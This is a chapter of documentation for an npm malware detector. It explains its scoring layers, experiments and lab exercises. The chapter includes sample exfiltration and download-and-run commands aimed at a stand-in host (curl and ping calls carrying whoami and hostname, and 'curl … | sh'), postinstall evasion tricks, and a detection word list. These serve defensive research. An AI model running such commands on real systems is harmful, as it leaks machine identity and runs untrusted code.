So it says "this went through the obfuscator", not "this is malware", and Stage 2 does not correct it: it called all 24 of the 24
such harmless packages it was asked about malicious. With `--clean only` the tool's work comes off first, and the model
flags 18 of the 200. `--count-model 0` turns it off. It costs about 2 ms per package.

**It is on by default by your own decision**, so be ready to explain it. What speaks for it: it is the only check of JavaScript in known
mode that needs no close copy among the references, it adds 1 false alarm in 600 on ordinary packages, and it is the core of
light mode (v21, chapter 10, section 10.3). What speaks against it: the table above.

## 5.17 Whole code shapes for the count model: `--grammar`

### Problem

Three tokens of context are very little code. A call such as `os.hostname()` already takes five
(`( . I I )`), so the model never sees one call together with the next. And its answer is a number: it cannot say
*which* code looked like malware.

### Idea

Join pieces that often stand together into one bigger piece first, and let the count model read the bigger
pieces. One step back can then cover a whole call, and each piece is something a person can read. (The shipped model
looks back exactly one piece: that caught as much as two and more than three.)

**Hardware picture: macro-op fusion.** A decoder sees that a compare is nearly always followed by a branch and passes
the two on as one operation. The program is the same; the units behind the decoder see fewer, larger steps, and the
same history buffer reaches further back. Here the fused pairs can be fused again, so one step can stand for
a whole statement.

**Software reality.** The 256 rules were made once, offline, by **Re-Pair** over malware and harmless code together: take
the pair of neighbours that occurs most often, give it a new number, replace it everywhere, repeat. Rule 200 may join
rule 7 with rule 31. A pair may only become a rule when it occurs in at least 5 unrelated groups of packages, so that
one malware campaign cannot write the grammar. The rules are built into the program and never change during
a scan; `grammar_join()` applies them in the order they were made, which gives the same result on every machine.

Two details keep the score honest:

- **One score, not two.** The model reads rules *in place of* tokens. If both had a vote, the same evidence would
  count twice.
- **Still bits per token.** A rule that stands for 8 tokens and costs 4 bits puts half a bit on each of them. So a
  window of the same number of tokens is judged by the same measure, however many rules it was joined into.

### What a report shows

For a flagged package the report lists `count_shapes`, up to 5 shapes that weighed most. For a test package that
collects data about the computer and sends it away they are `process.I.I`, `process.…`, `try { … } …`, `catch …` and `I.I()`
(`experiments/v18/README.md`). `I` is any name, `S` a string, `N` a number and `…` an open part
([legend](../running-guide.md#reading-code-shapes)). Shapes explain the score and decide nothing: harmless code is full of
`I.I()` too. Exercise 5.9 shows it on a lab package.

### What it changed, and a lesson about small numbers

The test was fixed before the
first run: 278 malware packages that Stage 1 misses, the same number of false alarms for both variants, and a 95% interval of the
difference that must lie above 0. Rules caught 37, tokens 16. That looks like a clear win, but the interval
reaches from −8 to +39, so **the gain is not proven and the option is off by default**. The reason is the measuring
setup: only 2 of about 365 harmless packages per part may be flagged, so the limit hangs on two or three packages. In
hardware terms, a trip level set by the third-highest noise peak of one capture moves when you take another
capture, and every count that depends on it moves along.

On the test sets the result stays 1,821 of 1,846 malware packages, and 36 instead of 34 of 600 harmless ones are flagged. The
model alone catches more than before, 295 instead of 160, but the other checks already had all of those.

## 5.18 k nearest references, and calibrate mode: `-C`

### Problem

A chunk is judged by its **single** closest malware reference (chapter 2, section 2.7). One
accidental match, a shared config, helper or template, is enough to flag it. The v10 triage counted
9 accidental matches and 8 shared templates among the 69 benign false alarms
(`experiments/v10/README.md`). Several close references **from different malware groups** would be
stronger evidence than one.

### Idea

**Hardware picture: voting between redundant sensors.** A safety system with three sensors does not
trip on one sensor's spike; it trips when two out of three agree (triple modular redundancy). A single
noisy sensor cannot cause a trip on its own.

**Software reality.** For each chunk, let `d1 ≤ d2 ≤ …` be the lowest NCD per malware group, and `T`
the chunk's threshold. The candidate rules (`decision_rules` in `src/decide.c`):

| Rule | Chunk flagged when |
|---|---|
| R1 (the default) | `d1 ≤ T` |
| R2, R3, R5 | `dk ≤ T`: at least k different groups within T |
| M2, M3, M5 | `mean(d1..dk) ≤ T` |

The benign check uses the same number against the closest benign distance. Every rule except R1 can only flag a subset of
what R1 flags, so it can lose false alarms and recall, never add them.

A **group** must be an independent source, or two versions of one package would count as two witnesses. With the layout of today's
references a group is therefore the package name without its version, spelled in one standard way.

### Who chooses the rule? Calibrate mode

Not a person looking at test results. `packguard calibrate` chooses it from the references alone, by **leave-one-out**:

1. Draw 2,000 malware packages and up to 2,000 benign ones with a fixed seed. (There are 1,949 benign references, so it takes them all.)
2. Hide every version of a malware package's name from the references, scan it with the rest, and note for every rule
   whether it is caught: the **package recall**.
3. Hide each benign package in the same way and scan it: the **false-alarm rate**.
4. Among the rules that lose at most 1 point of recall against R1, take the one with the fewest false alarms. R1 always
   qualifies, so "no gain" is a possible answer.
5. Write `calibration.json`: the rule, every rule's rates with 95% intervals, and a fingerprint of the references, so that a scan with
   `-C` can warn when they changed.

One scan per hidden package answers for all seven rules at once.

**Hardware picture: calibrating an instrument against reference standards.** You calibrate a meter
against known standards in the lab, not against the device you are about to test. Then you measure the
device once and report what the meter says.

### What it changed

On the p100 references (`experiments/v12/README.md`):

| Rule | Package recall | False alarms |
|---|---|---|
| **R1, chosen** | 75.1% | 6.2% |
| M2 | 72.5% | 3.2% |
| R2 | 65.6% | 1.6% |
| R5 | 52.1% | 0.4% |

M2 halves the false alarms but loses 2.6 points of recall, more than the 1 point allowed. So calibrate chose R1, and
nothing changed: **no gain on this dataset**. The rules stay for other references. The tolerance also stays at 1 point:
raising it now, so that M2 passes, would be fitting the rule to a result already seen.

**Do not mix up two recalls.** 75.1% here and 98.7% in chapter 9 measure different things. Calibrate hides a package's whole name
first, and the references keep only a few packages per code shape, so a hidden package often has no near copy left. Its recall
is for comparing rules with each other, not a forecast.

## 5.19 How the layers fit together

The features were not collected at random. They form a pipeline in which each layer removes more of what an attacker can
change for free, and keeps what the attack needs to work:

```
file → normalise → syntax tree → grammar rules (off) → count model → one score in bits
  │         │            │
  └─ NCD    └─ NCD       └─ NCD (AST view, off)
```

Think of an interpreter: characters, tokens, tree, meaning. Every step only transforms; only the last one decides.

**The trade-off.** Deeper layers are harder to fool by rewriting (invariance), but they make more programs look alike, benign
ones included (discrimination). `module .exports ={I :S }` already matches malware after the normalised view; that was the short-chunk
problem of v10. So the raw and normalised views stay, and deeper layers stand next to them, never in their place.

**Two ways to use the same idea.** The distances compare a file with **every sample** and can name the one it copies. The count
model compares it with a **summary of all samples**: it cannot name a copy, but its cost does not grow with the number
of references, and it needs none of them at scan time. That difference is what makes light mode possible (chapter 10, section
10.3).

## 5.20 Install tracing: `--trace`

### Problem

npm runs `preinstall`, `install` and `postinstall` by itself, so malware likes to start there. Up to v18 Stage 1 read only that one line. Three
simple tricks got past it:

- `"postinstall": "node build.dat"`: the file is JavaScript, but it is not called `.js`, so no view ever read it;
- `"postinstall": "sh setup.sh"`: the commands sit in a shell file, which nothing read;
- `"postinstall": "npm run setup"`: the command sits one line further down in the same `package.json`.

### Idea

Follow the line to what it starts, and judge that.

**Hardware picture: following a boot chain.** The reset vector holds one jump. Whoever inspects only the vector sees an address and nothing
else. You follow it to the boot loader and from there to the image, and you inspect those.

**Software reality.** Nothing is started. `trace_install()` only reads text (chapter 4, section 4.23):

| The command | What the scanner does |
|---|---|
| starts a JavaScript file, whatever its name | the file is compared and counted like every `.js` file; the keyword rule reads it together with the local files it loads |
| starts a shell file | its lines count as more install commands |
| `npm run x`, `yarn x` | that script counts as more install commands |
| anything else (`python setup.py`, a file that is not in the package) | one line in the report that says so. It never flags |

It goes at most 3 steps deep (since v21 in light mode to the end), reads every file once and never leaves the package. The report lists all of it under `install_trace`.

### What it changed

The spec fixed the limits before the first run (`specs/stage1-install-tracing.md`), and the two halves came out differently (`experiments/v19/README.md`):

- **Reading files under any name passed.** The same malware as `build.js` and as `build.dat` now gets the same verdict, the same scores and the same matches.
  So tracing is on in known mode.
- **The keyword rule on started JavaScript files failed, clearly.** It flags 99 of 591 harmless packages (16.8%, at most 33 were allowed) and catches 1 of 295 missed
  malware packages (20 were needed). It is reported, but it has no vote.

**Why it failed is worth knowing.** Harmless packages such as `ffmpeg-static` and `ngrok` download a program in their `postinstall` file. That is "uses the network and runs a command", exactly
what the rule looks for. On one line of shell this combination is rare; in a whole JavaScript file it is ordinary. It is the watchdog of section 5.15 again, moved back to a busy bus.

**An honest gap in that measurement.** Of the 295 malware packages, 87 only start a `.js` file, and the project's stored copies do not hold that command any more. The originals
were not fetched. More malware could have been caught, but the rule would still have failed on the harmless side.

**Its limits.** Tracing sees only what is in the package. A file that is downloaded or built during the install, a name that is put together from variables, or a Python
program ends as "cannot be read". A command that tracing finds in a shell file can flag the package, but Stage 2 is not shown it: the chunks of the report hold only the install
line itself. Shell files also cost false alarms, see the next section.

## 5.21 The count model of install commands: `--script-model`

### Problem

The keyword rule of section 5.15 is a list of words that somebody wrote. `ping -c 1 $(hostname).example.com` sends the computer's name away and uses none of its network words.

### Idea

The idea of section 5.16 again, on another kind of text: count which character follows which in the install commands of malware and of harmless packages, and ask which of the
two tables predicts a new command better.

**Hardware picture: the same two branch predictors, warmed up on another instruction set.** The machine is the same (`count_model.c`), only the tables differ.

**Software reality.** A symbol is one character here: 128 ASCII characters and one more for everything else, so 129. The model looks back 3 characters, a window is 64 characters, and any window above
**0.0000** bits per character flags the package: malware's table only has to be the better one. Commands that only start a file or an `npm run` script are left out, because what
they start is judged. The tables hold 24,096 runs and take 85 KB.

The harmless side needed new data. v15 had searched npm by keyword, so v19 drew 100,000 package names at random: 667 of them have an install script worth
counting. Half were counted, the other half only measured false alarms.

### What it changed

| | Limit, fixed before | Count model | Keyword rule |
|---|---|---|---|
| Missed malware packages with a script, caught | at least 183 of 207 | **185** (89.4%) | 173 |
| Harmless packages of v15, flagged | at most 18 of 1,302 | **7** (0.5%) | 18 |
| New harmless packages, flagged | at most 1% | **2 of 333** (0.6%) | 2 |

It passed all three, so it is on in known mode and has the vote. It passed **narrowly**: 183 were needed.

**Read the last row with care.** None of the 333 packages was counted, but 174 of them repeat a text that was, because many packages share the same
install line. Among the 159 with a text of their own the same 2 are 1.3%, above the 1%. The spec counts packages, so the part passed; on texts it would not have.

### The gap you must know

**The model does not recognise "download and run".** Made-up commands, scored after the measurement:

| Command | Score | Model | Keyword rule |
|---|---|---|---|
| `curl http://example.invalid/$(whoami)/$(hostname)` | 1.03 | flags | flags |
| `ping -c 1 $(hostname).example.invalid` | 0.28 | flags | – |
| `curl -s http://example.invalid/x \| sh` | −0.98 | **–** | flags |

**Why:** both sides must give the same number of characters, and there is little harmless text. So every malware script is cut to its first 19 characters. (Equal amounts matter,
because a table that has seen more text predicts everything a little better.) The model has seen how thousands of `curl` lines *start*, and never the `| sh` at their end. In hardware terms, the capture buffer was too short, and the
trigger event lies behind its edge.

Nothing was changed after this was found, because the spec forbids changes after a result. That is a rule worth defending: whoever repairs the model until the test looks good
no longer has a test. What to do about it is an open decision (chapter 10, section 10.6).

**The other cost: shell files.** Of 49 harmless packages whose install script starts a shell file, 12 are now flagged; before v19 none was. A setup script of 50 lines gives a window of 64 characters many
chances to look odd. Such packages are rare, about 2% of the harmless packages with an install script.

## 5.22 Names that stay visible: `--fixed-names`

### Problem

The normalised view and the syntax tree hide every name and every string, because an author can change them for free. But some cannot be changed:

```js
require('child_process').exec('curl http://example.invalid/' + os.hostname())
require('./table').find('first row of the list' + rows.next())
```

Up to v19 both lines become the same text, `require (S ).I (S +I .I ())`. The first runs a command and sends the computer's name away. The second reads a table. The author of the first line may call a variable whatever they like, but
`exec`, `hostname` and `child_process` are names that Node gave out. Rename them and the program stops working.

### Idea

Hide only what the author can choose.

**Hardware picture: a bus trace.** Data on the bus can be anything, so you mask it before you compare two traces. The addresses of the peripherals are fixed by the board. Mask those too, and writing to the network card looks like writing to a
lamp.

**Software reality.** With `--fixed-names 1` the two lines become

```
require ("child_process" ).exec ("CMD" +I .hostname ())
require (S ).I (S +I .I ())
```

- **Names** stay when Node or the browser fixes them *and* they stand where the author has no choice: after a dot, as a key, as an imported name. A variable that happens to be called `exec` is still `I`. Standing alone, only the 66 real globals stay, such as `fetch` in `fetch(x)`.
- **Strings** stay hidden, but say what kind they are when that matters: `"WEB"` for a web address, `"IP"`, `"CMD"` for a shell command, `"SECRET"` for the path of keys or passwords. The name of a built-in module is written out. The address itself never is, because the
  attacker changes it every week.

The list of names comes from Node and Chrome themselves, not from malware (chapter 4, section 4.24). The rule for picking them was written down before the first score.

The same change applies to the normalised view, to the syntax tree and to the count model, which got new tables counted on the new text.

### What it changed and what it costs

Judged once, against limits that were on GitHub before the first score (`experiments/v20/README.md`). Every package had its own name taken out of the references:

| | Names hidden (v19) | Names visible (v20) | Limit |
|---|---|---|---|
| Malware caught | 1,717 of 2,000 (85.9%) | **1,753 of 2,000** (87.7%; 86.1 to 89.0%) | at least 1,697 |
| Harmless packages flagged | 134 of 1,949 (6.9%) | **152 of 1,949** (7.8%; 6.7 to 9.1%) | at most 153 |

**It passed, by one harmless package.** So it is on, because the rule said so beforehand. Say both halves of the result at the fair:

- On the malware side 47 packages are gained and 11 lost. That is far beyond chance.
- On the harmless side 33 are flagged that were not before, and 15 no longer are. That is probably a real rise too, about 1 more false alarm in 100 packages.

**On the six test sets the price shows and the gain does not:** the same 1,822 of 1,846 malware packages, and 44 instead of 34 of 600 harmless ones flagged (7.3%; 5.5 to 9.7%). One possible reason is that the limits for distances (0.65, margin 0.07) were chosen for text with hidden names; that has not been examined.

**What did get much better is the count model.** By itself it finds 335 of the 662 test packages that share nothing with the references, 50.6%, at 3 of 600 false alarms. With hidden names it was 14. `exec` after `child_process` says more than `I` after `I`. The distances find those packages too, so the total does not move, but this is what light mode was then built on
(v21, chapter 10, section 10.3).

Why accept the price? The spec did not ask for a gain at all. It treats the old view as an error: hiding `hostname` protects nobody, because nobody can rename it. The limits only made sure that correcting the error does not break the detector.

**Known gaps,** found by the review after the settings were fixed, and left as they are for that reason: in the normalised view, a variable in a list inside a function (`var a, exec, b;`) can stay visible, and a template string such as `` `Date must be ${x}` `` can count as a
shell command, because `date` is a program and `${` looks like a shell variable. The syntax tree has neither error, but it gives a template string with `${` no kind at all, so it misses the command in `` `curl ${x}` ``. And a name that is put together, `os['host' + 'name']`, shows up only after `--clean`.

## 5.23 Points for telling words: `--word-points`

### Problem

The count model asks how *usual* each token is after the ones before it, in a window of code. It cannot say "this package asks for the computer's name, runs a command and opens a web address, and hardly any harmless package does all three", because the three may stand
in three files.

### Idea

Give every visible word points for how much more often malware uses it, and add them up over the whole package.

```
points = log2( share of malware packages that use the word / share of harmless ones )
```

A word that is 8 times as common in malware gets 3 points. A word that is equally common in both gets 0 and drops out.

**Hardware picture: a weighted voter.** Several weak sensors, each with a fixed gain that was measured on the bench, feed one adder with one comparator behind it.

**Software reality.** It is a counter and a division, no training. Each word counts once per package, whether it stands there once or a thousand times, so nobody can drown it in repetitions. A word needs at least 5 unrelated groups of packages behind it, so that one family of
malware cannot make its own habits look telling. And no word gets points below zero: otherwise an attacker would paste in a few harmless words to pull the sum down.

**It explains itself.** The report lists every word it found with its points, for example `userInfo` or `execSync`. For JavaScript in known mode, no other check says so plainly *why*.

### What it changed, and why it is off

Eleven words are left, each at least 16 times (4 points) as common in malware: `getServers` 8.2, `userInfo` 7.9, `freemem` 7.6, `totalmem` 5.6, the module `dns` 5.5, `loadavg` 4.8, `uptime` 4.5, `execSync` 4.5, `setAutoPadding` 4.2,
`scryptSync` 4.1 and `networkInterfaces` 4.1. Above 5.3963 points together a package is flagged. So the five heaviest are enough alone, and `execSync` needs company.

**"Why is `child_process` not on the list?"** Expect that question. Malware uses it far more often (43% of the groups with JavaScript against 6%), but that is 2.8 points, and only words with 4 or more were kept. `hostname` has 3.6. And `exec` has just 0.8, because it is also the name of JavaScript's text search.

| | Result | Limit | |
|---|---|---|---|
| Malware that everything else misses, caught | **13 of 247** (5.3%; 3.1 to 8.8%) | at least 20 | **failed** |
| More harmless packages flagged | 9 of 1,949 (0.5%) | at most 19 | passed |
| Packages that start a file at install, flagged | 26 of 591 (4.4%; 3.0 to 6.4%) | at most 33 | passed |

One of three limits was missed, so by the rule it is **off by default**. It stays in the program behind its switch.

**Why did it catch so little?** Not because the points are blind. On the six test sets they flag 856 of 1,846 malware packages and only 2 of 600 harmless ones. But another check had flagged every one of the 856 already. A program that uses many of these words mostly looks like known malware anyway, and the packages that everything else misses are the quiet
ones. A detector that is good alone can still add nothing to a team.

**A warning for the 26 of 591.** They are larger packages: 13 of the 113 over 1 MB are flagged, but 2 of the 138 under 10 KB. A big program holds more different words, so it gathers more points without doing anything wrong. Adding up over a whole package has that built in.

## Exercises

All from the repository root.

### 5.1 The normalised view catches the renamed copy

```powershell
$lab = "docs\stage1-guide\lab"
foreach ($t in "copy@1.0.0", "renamed@1.0.0", "unrelated@1.0.0") {
  $r = build\packguard.exe -p 0 -n 1 "$lab\refs" "$lab\targets\$t" | Out-String | ConvertFrom-Json
  "{0,-16} raw {1}  normalised {2}  view {3}" -f $t, $r.score_raw, $r.score_normalized, $r.score_view
}
```

**What you should see:** `renamed` has raw about 0.77 but normalised 0.0000: its token stream is
byte-identical to the reference's, so the exact hash matched. `unrelated` stays high in both views
(normalised about 0.76). Open the two files side by side and see how different they look.

### 5.2 Repeat collapsing removes padding

```powershell
$lab = "docs\stage1-guide\lab"
foreach ($x in 0, 1) {
  $r = build\packguard.exe -p 0 -n 1 -x $x "$lab\refs" "$lab\targets\padded@1.0.0" | Out-String | ConvertFrom-Json
  "-x {0}: normalised {1}" -f $x, $r.score_normalized
}
```

**What you should see:** about 0.218 without collapsing, 0.0000 with it. The 40 dead functions
normalise to 40 copies of the block `function I (){return null }`, which repeats far more than 3
times and is dropped.

### 5.3 Payload decoding, inline and as files

```powershell
$lab = "docs\stage1-guide\lab"
foreach ($e in 1, 2) {
  $r = build\packguard.exe -p 0 -n 1 -e $e "$lab\refs" "$lab\targets\encoded@1.0.0" | Out-String | ConvertFrom-Json
  "-e $e"
  $r.chunks | ForEach-Object { "  raw  {0,-20} ncd {1}  {2}" -f $_.file, $_.ncd, $_.match.file }
  $r.normalized_chunks | ForEach-Object { "  norm {0,-20} ncd {1}  {2}" -f $_.file, $_.ncd, $_.match }
}
```

**What you should see:** with `-e 1`, one raw chunk at about 0.98 (the base64 wrapper looks like
nothing) and one normalised chunk at about 0.158 (the decoded calendar inlined next to the wrapper
tokens). With `-e 2`, an extra file `index.js#payload1` appears in both views: about 0.19 in the raw
view and 0.0000 in the normalised view, both matching `calendar`.

Why 0.19 and not 0.04, like the plain copy in exercise 5.5? Line endings. Git on Windows writes the lab files with CRLF, but
the code hidden in the base64 string still has the LF it was encoded with. One invisible byte per line is enough to move the raw view.
With LF files the same exercise gives 0.04. The normalised view drops line breaks and does not notice.

### 5.4 The tiny-chunk rule and its fallback

```powershell
$lab = "docs\stage1-guide\lab"
$r = build\packguard.exe -p 0 "$lab\refs" "$lab\targets\tiny@1.0.0" | Out-String | ConvertFrom-Json
$r | Select-Object score, low_confidence | Format-List
$r.chunks | Select-Object file, ncd, ignored | Format-List
```

**What you should see:** a score of about 0.98, `low_confidence` `True`, and the chunk **not**
marked ignored. The file is 44 bytes, under `-m 256`, so it was ignored at first; but it is the
package's only chunk, so the fallback un-ignored it. That is also why `ignored_small_chunks` is
missing from the report: after the fallback the count is 0.

### 5.5 The benign veto and a copied library

The target `calendar-clone@2.0.1` is a copy of the calendar code, which sits in both the
"malware" references and the benign references, like a real library copied into a malicious
package:

```powershell
$lab = "docs\stage1-guide\lab"
foreach ($t in "calendar-clone@2.0.1", "copy@1.0.0") {
  $r = build\packguard.exe --mode known -B "$lab\benign" "$lab\refs" "$lab\targets\$t" | Out-String | ConvertFrom-Json
  "{0,-22} flagged {1}  vetoed {2}  raw malware {3}  raw benign {4}" -f $t, $r.flagged, $r.benign_vetoed, $r.chunks[0].ncd, $r.chunks[0].benign_ncd
}
```

**What you should see:** `calendar-clone` has a malware NCD of about 0.04, far under 0.70, but it
is **not** flagged: its benign NCD is 0.0000, and `benign_vetoed` is 2 (one raw chunk, one
normalised chunk). `copy` is flagged: it is close to the invoice "malware" and far from every
benign file (about 0.87). Why is the benign side exactly 0 while the malware side is 0.04 for the
same bytes? The benign sets are built with the exact hash table, the raw malware set is not
(last argument of `load_references_from()` where `src/main.c` calls it).

### 5.6 Closest groups

```powershell
$lab = "docs\stage1-guide\lab"
$r = build\packguard.exe -p 0 -k 3 "$lab\refs" "$lab\targets\renamed@1.0.0" | Out-String | ConvertFrom-Json
$r.chunks[0].near
```

**What you should see:** two groups, `groupA` about 0.77 and `groupB` about 0.90, although `-k 3`
asked for three. `groupC` held only the re-export stub, which `-b 1` dropped, so it has no
reference left to be close to.

### 5.7 The AST view sees through a rewritten structure

The target `restructured@1.0.0` is the invoice code rewritten the way a minifier does it: arrow
functions, comma expressions, `?:` instead of `if`, `t["price"]` instead of `item.price`. It computes
the same results.

```powershell
$lab = "docs\stage1-guide\lab"
foreach ($t in "renamed@1.0.0", "restructured@1.0.0", "unrelated@1.0.0") {
  $r = build\packguard.exe --mode known -a 0.45 "$lab\refs" "$lab\targets\$t" 2>$null | Out-String | ConvertFrom-Json
  "{0,-19} raw {1}  normalised {2}  AST {3}  AST flagged {4}" -f $t, $r.score_raw, $r.score_normalized, $r.score_ast, $r.ast_flagged
}
```

**What you should see:** for `restructured`, raw about 0.63 and normalised about 0.64, but AST about
0.19. The normalised view, which gave the renamed copy a perfect 0.0000, does no better than the raw
bytes here. `unrelated` stays high in all three (AST about 0.72). Why is it 0.19 and not 0? Exactly two
differences are left between the two trees: the rewritten file stores its functions in variables
(`L = t => …` instead of `function lineTotal(item)`), and it writes `100 * e` where the original has
`net * 100`. No rule covers either.

### 5.8 Taking an obfuscator's work off

The target `obfuscated@1.0.0` is the invoice code after `javascript-obfuscator` 5.12.2 with its default
options. Open it first: the word `Invoice` is there, but far from where it is used.

```powershell
build\packguard.exe clean "docs\stage1-guide\lab\targets\obfuscated@1.0.0\index.js"
```

**What you should see:** the invoice code on one line, with every string back in place and the table, the
decoder and the rotation loop gone. The names stay `_0x544f45`; the normalised view hides names anyway. The
last line says `tables 1, strings 26`.

Now scan it both ways, with all three views and the count model off, so that only distances decide:

```powershell
$lab = "docs\stage1-guide\lab"
foreach ($m in "off", "only") {
  $r = build\packguard.exe --mode known -a 0.45 --count-model 0 --clean $m "$lab\refs" "$lab\targets\obfuscated@1.0.0" 2>$null | Out-String | ConvertFrom-Json
  "{0,-5} raw {1}  normalised {2}  AST {3}  flagged {4}" -f $m, $r.score_raw, $r.score_normalized, $r.score_ast, $r.flagged
}
```

**What you should see:** with `off`, raw about 0.87, normalised about 0.77, AST about 0.70, and the copy is
**not** flagged. With `only`, raw about 0.67, normalised about 0.33, and AST exactly 0.0000. Why does the
normalised view stay at 0.33? The tool also joined statements with commas and moved `const` declarations
together, and only the AST view's standard form undoes that. Here the two layers need each other: cleaning
brings the words back, and the AST view ignores how the statements are written.

### 5.9 The count model, and what it really recognises

```powershell
$lab = "docs\stage1-guide\lab"
foreach ($t in "obfuscated@1.0.0", "copy@1.0.0", "pinger@1.0.0") {
  $r = build\packguard.exe --mode known --grammar 1 -B "$lab\benign" "$lab\refs" "$lab\targets\$t" 2>$null | Out-String | ConvertFrom-Json
  "{0,-18} count score {1}  limit {2}  flagged by it {3}" -f $t, $r.count_score, $r.count_threshold, $r.count_flagged
  $r.count_shapes | Format-Table shape, bits, times -AutoSize
}
```

**What you should see:** `obfuscated` scores about 0.92, far above the limit of 0.1208, and its shapes are `I(I(N))`, `I[I(N)]`,
`I[I(N)](…)`, `I(N)` and `N`: the obfuscator's calls into its string table. The other two stay near 0.

But all three files are harmless. `obfuscated` is the invoice calculator. The model is right that this code is built like much of the malware
it was counted from, and wrong about what that means. This is the open problem of sections 5.16 and 9.7 in one command. Add
`--clean only` to it and see the score fall below 0. Then leave out `--grammar 1`: the score is about 1.84, the limit 0.6866, and
no shapes are listed. That is not "twice as suspicious" as 0.92: it comes from other tables with a shorter window. Only the distance to its own limit means something.

### 5.10 Bits, by hand

A token has probability 1/8 under the benign table and 1/2 under the malware table. How many bits of evidence is that? (Answer:
3 − 1 = 2 bits towards malware.) How many tokens like this does a window of 256 need to pass the limit of 0.6866, if all others are neutral?
(Answer: 0.6866 · 256 ≈ 176 bits, so 88 tokens. For v17's tables it was 0.1852 · 1,024 ≈ 190 bits, 95 tokens: nearly the same evidence, but it may now stand closer together.) Then explain why summing over a whole 200 KB file instead of a window could hide a
2 KB payload.

### 5.11 What would R2 decide?

Ask the scanner for the two closest groups of three lab targets:

```powershell
$lab = "docs\stage1-guide\lab"
foreach ($t in "copy@1.0.0", "calendar-clone@2.0.1", "unrelated@1.0.0") {
  $r = build\packguard.exe -p 0 -k 2 "$lab\refs" "$lab\targets\$t" 2>$null | Out-String | ConvertFrom-Json
  "{0,-22} {1}" -f $t, (($r.chunks[0].near | ForEach-Object { "$($_.group) $($_.ncd)" }) -join ", ")
}
```

**What you should see:** `copy` with `groupA` about 0.036 and `groupB` about 0.87; `calendar-clone` with `groupB`
about 0.037 and `groupA` about 0.87; `unrelated` with both above 0.86. Now decide by hand with T = 0.70: R1 flags
`copy` and `calendar-clone`, R2 flags none of them. In the lab each family has only one member, so R2 cannot fire.

### 5.12 Calibrate on almost nothing

```powershell
$lab = "docs\stage1-guide\lab"
build\packguard.exe calibrate -B "$lab\benign" -o "$env:TEMP\lab-calibration.json" "$lab\refs"
(Get-Content "$env:TEMP\lab-calibration.json" -Raw | ConvertFrom-Json).rules[0].package_recall
```

**What you should see:** a table of the seven rules, and R2 marked as chosen. The recall is 0 of 3 for every rule, because each
lab family has one member, and hiding it leaves no relative. The last line shows the 95% interval of that 0%: from 0 to 56%. Calibrate
followed its rule correctly and the answer is still worthless, because 3 packages cannot support any choice. Look at the interval before you
believe a percentage.

### 5.13 Visible names and telling words

The target `names@1.0.0` calls `execSync`, `hostname` and `createWriteStream`. One reference calls the same three functions, the other one three functions of its own:

```powershell
$t = "tests\write_package_test"
foreach ($f in 0, 1) {
  $r = build\packguard.exe --mode known -M 0 --fixed-names $f "$t\refs_words" "$t\targets_words\names@1.0.0" 2>$null | Out-String | ConvertFrom-Json
  $c = $r.normalized_chunks[0]
  "--fixed-names {0}: length {1}, distance {2}, closest {3}" -f $f, $c.length, $c.ncd, $c.match
}
```

**What you should see:** a distance of 0.0000 both times, but with `0` the closest file is `other@1.0.0`, the wrong one: with hidden names all three files are the same 25 bytes, so the first one wins. With `1` the text has 55 bytes and the closest file is
`same@1.0.0`.

Now the points of three small packages:

```powershell
$t = "tests\write_package_test"
foreach ($p in "words", "one_word", "variables") {
  $r = build\packguard.exe --mode known --word-points 1 "$t\refs_words" "$t\targets_words\$p@1.0.0" 2>$null | Out-String | ConvertFrom-Json
  "{0,-10} score {1}  limit {2}  flagged {3}:  {4}" -f $p, $r.word_points.score, $r.word_points.threshold, $r.word_points.flagged, (($r.word_points.words | ForEach-Object { "$($_.word) $($_.points)" }) -join ", ")
}
```

**What you should see:** `words` with 17.8 points from `userInfo`, `dns` and `execSync`, flagged. `one_word` runs `git status` and has 4.5 points, not flagged. `variables` has a *variable* called `execSync` and gets 0. Open the three files and check each verdict by hand: which of
them would you call suspicious, and does the list of words really tell you?
